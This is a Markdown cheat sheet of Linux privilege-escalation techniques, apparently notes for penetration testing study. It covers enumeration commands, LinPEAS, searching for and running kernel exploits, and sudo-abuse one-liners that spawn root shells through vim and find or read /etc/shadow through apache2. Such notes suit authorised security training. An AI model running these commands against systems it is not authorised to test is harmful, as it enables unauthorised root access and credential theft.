# Linux Enumeration

> Collect system information to identify potential **Privilege Escalation Vectors**.

---

## System Information

### Hostname

```bash
hostname
```

**Purpose**
- Display the target hostname (may reveal the server's role).

---

### Kernel & OS Information

```bash
uname -a
cat /proc/version
cat /etc/issue
```

**Purpose**
- Identify the Linux distribution and kernel version.
- Search for potential Kernel Exploits.

---

## User Enumeration

### Current User & Groups

```bash
id
```

**Purpose**
- Display the current user and group memberships.
- Look for privileged groups (e.g., `sudo`, `docker`, `lxd`, `adm`, `disk`).

---

### Sudo Privileges

```bash
sudo -l
```

**Purpose**
- List commands that can be executed with `sudo`.

---

### Environment Variables

```bash
env
```

**Focus On**
- `PATH` → Check for possible **PATH Hijacking** opportunities.

---

## Process Enumeration

### Running Processes

```bash
ps aux
```

**Purpose**
- Identify services running as **root**.
- Look for unusual processes or exposed credentials.

---

### Command History

```bash
history
```

**Purpose**
- Search for passwords, tokens, SSH commands, or sensitive administrative commands.

---

## Automated Enumeration (LinPEAS)

### Run LinPEAS

```bash
chmod +x linpeas.sh
./linpeas.sh
```

### Filter Important Results

```bash
./linpeas.sh | grep -Ei "sudo|SUID|Capabilities|Cron|Writable|Password|SSH|Docker|LXD|Kernel|NFS"
```

**Focus On**
- Sudo privileges
- SUID binaries
- Linux Capabilities
- Cron Jobs
- Writable files/directories
- Passwords & Credentials
- SSH Keys
- Docker / LXD
- Kernel Version
- NFS Shares

---

## Useful `find` Commands

### SUID Files

```bash
find / -perm -u=s -type f 2>/dev/null
```

Search for SUID binaries.

---

### Writable Directories

```bash
find / -writable -type d 2>/dev/null
```

Search for writable directories.

---

### Writable Files

```bash
find / -writable -type f 2>/dev/null
```

Search for writable files.

---

### Linux Capabilities

```bash
getcap -r / 2>/dev/null
```

List files with Linux Capabilities.

---

### Interesting Files

```bash
find / -name "*.conf" 2>/dev/null
find / -name "*.bak" 2>/dev/null
find / -name "*.log" 2>/dev/null
```

Search for configuration, backup, and log files that may contain useful information.

# Kernel Exploits

## Idea

Exploit a vulnerability in the Linux Kernel version to gain `root` privileges.

---

## Methodology

### 1. Identify Kernel Version

```bash
uname -a
```

---

### 2. Search For Exploits

Use:

```bash
searchsploit <kernel version>
```

Other sources:

- Google
- Exploit-DB
- Linux Exploit Suggester

---

### 3. Run The Exploit

After confirming the exploit matches the target system:

```bash
./exploit
```

**Result**

- Gain root privileges.

---

## Notes

- Make sure the exploit matches the kernel version.
- Some kernel exploits can crash the system.
- Understand the exploit before running it.

---

# Sudo Privileges

## Check Sudo Permissions

```bash
sudo -l
```

**Purpose**

- List commands that can be executed with `sudo`.
- Identify binaries that can be abused for privilege escalation.

---

## GTFOBins

https://gtfobins.github.io/

**Idea**

- Search allowed sudo binaries in GTFOBins to find possible privilege escalation techniques.

---

# Exploiting Program Features

Some programs do not have a direct exploit, but their built-in features can be abused for privilege escalation.

---

## Examples

- `vim`
- `find`
- `tar`
- `zip`
- `apache2`

---

## Idea

Look for options that allow:

- Execute commands.
- Read sensitive files.
- Write files.
- Load alternative configurations.

---

## Execution Examples

### Vim

```bash
sudo vim -c ':!/bin/sh'
```

**Result**

- Root shell.

---

### Find

```bash
sudo find . -exec /bin/sh \; -quit
```

**Result**

- Root shell.

---

### Apache2

```bash
sudo apache2 -f /etc/shadow
```

**Idea**

- Abuse program options to access sensitive information.
